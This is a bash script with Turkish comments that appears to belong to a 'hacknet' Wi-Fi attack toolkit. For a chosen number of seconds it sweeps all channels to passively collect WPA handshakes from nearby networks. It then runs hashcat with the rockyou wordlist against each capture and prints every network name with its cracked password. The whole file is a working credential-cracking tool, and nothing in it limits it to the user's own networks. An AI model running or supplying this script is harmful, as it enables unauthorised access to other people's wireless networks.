#!/bin/bash
# supur — ALAN SUPURME: pasif toplu handshake (tum kanallar) + yakalanan HER agi otomatik kir.
# Mac dahili kart deauth ATAMAZ -> bu PASIF: kapsama suresince dogal baglanan cihazlarin
# handshake'leri toplanir, sonra hepsi hashcat ile kirilir. Kullanim: supur.sh [sure_sn]
SECS="${1:-120}"
DIR="$(cd "$(dirname "$0")" && pwd)"
PY="${HN_PY:-python3}"
STORE="$HOME/.hacknet/handshakes"
WL="${2:-$HOME/rockyou.txt}"

echo "════════ ALAN SUPURME (${SECS}sn pasif hasat) ════════"
echo ">> Tum kanallar gezilip dogal baglanan cihazlarin handshake'leri toplaniyor..."
rm -f /tmp/hn_fishing.stop
bash "$DIR/mac_fishing.sh" >/tmp/supur_fish.log 2>&1 &
sleep "$SECS"
touch /tmp/hn_fishing.stop          # fishing durur: yakalananlari depoya yazar + WiFi reconnect
sleep 8

echo ">> Yakalananlar kiriliyor (hashcat: akilli+default+rockyou)..."
[ -f "$STORE/index.tsv" ] || { echo "Hic handshake yakalanmadi (kimse baglanmadi). Daha uzun sure dene."; exit 0; }
# bu supurmede yazilan benzersiz pcap'ler
declare -A done
while IFS=$'\t' read -r epoch t ssid bssid ch st pcap; do
  [ -z "$ssid" ] && continue; [ -n "${done[$pcap]}" ] && continue; done[$pcap]=1
  [ -s "$pcap" ] || continue
  PW=$(bash "$DIR/hccrack.sh" "$pcap" "$WL" 2>/dev/null | grep -oE "BULUNDU: '[^']+'" | sed "s/.*'\(.*\)'/\1/" | head -1)
  printf "  %-24s -> %s\n" "$ssid" "${PW:-(bulunamadi)}"
done < "$STORE/index.tsv"
echo ">> Bitti. Detay: HACKNET 'YAKALANAN HS'."
